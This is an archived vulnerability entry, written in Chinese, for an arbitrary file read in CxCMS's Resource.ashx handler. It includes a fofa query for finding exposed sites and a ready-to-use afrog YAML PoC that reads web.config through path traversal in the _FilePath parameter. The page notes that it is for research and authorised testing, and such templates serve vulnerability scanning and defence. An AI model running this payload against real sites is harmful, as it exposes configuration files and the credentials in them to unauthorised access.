---
title: 'cxcms-arbitrary-file-read: CxCMS Resource.ashx 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CxCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cxcms-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/y6TioYZWIoBdH3qJznf579XjHrIG3hDOUNvVApMP63n-_1Ggeryd3J2224SoUa62boY0nG2OglhVNO91a_daIBiSKVpqW7JCDp-D8ntxu0FGbL49CymVlK6sd0F24VaKc4M
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/CxCMS-Resource.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/cms/CxCMS/CxCMS%20Resource.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.ddpoc.com/DVB-2023-4653.html
- https://wooyun.laolisafe.com/bug_detail.php?wybug_id=wooyun-2015-0101188
- https://github.com/Threekiii/Awesome-POC
---

# cxcms-arbitrary-file-read: CxCMS Resource.ashx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y6TioYZWIoBdH3qJznf579XjHrIG3hDOUNvVApMP63n-_1Ggeryd3J2224SoUa62boY0nG2OglhVNO91a_daIBiSKVpqW7JCDp-D8ntxu0FGbL49CymVlK6sd0F24VaKc4M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CxCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CxCMS存在任意文件读取，由于/Sys/Handler/Resource.ashx页面 _FilePath参数过滤不严，导致可以读取系统敏感文件。fofa-query: "Powered by CxCms"

## PoC

```yaml
id: cxcms-arbitrary-file-read

info:
  name: CxCMS Resource.ashx 任意文件读取漏洞
  author: daffainfo
  severity: high
  verified: true
  description: |
    CxCMS存在任意文件读取，由于/Sys/Handler/Resource.ashx页面 _FilePath参数过滤不严，导致可以读取系统敏感文件。
    fofa-query: "Powered by CxCms"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/CxCMS%20Resource.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md

rules:
  r0:
    request:
      method: GET
      path: /Sys/Handler/Resource.ashx?_FilePath=../../web.config
    expression: response.status == 200 && response.body.bcontains(b'<!--编辑器设置-->')
expression: r0()
```

独立文件：[`pocs/2025/2025_cxcms-arbitrary-file-read-cxcms-resource-ashx-任意文件读取漏洞.yaml`](../../pocs/2025/2025_cxcms-arbitrary-file-read-cxcms-resource-ashx-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cxcms-arbitrary-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/CxCMS-Resource.ashx-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/cms/CxCMS/CxCMS%20Resource.ashx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.ddpoc.com/DVB-2023-4653.html
- https://wooyun.laolisafe.com/bug_detail.php?wybug_id=wooyun-2015-0101188
- https://github.com/Threekiii/Awesome-POC
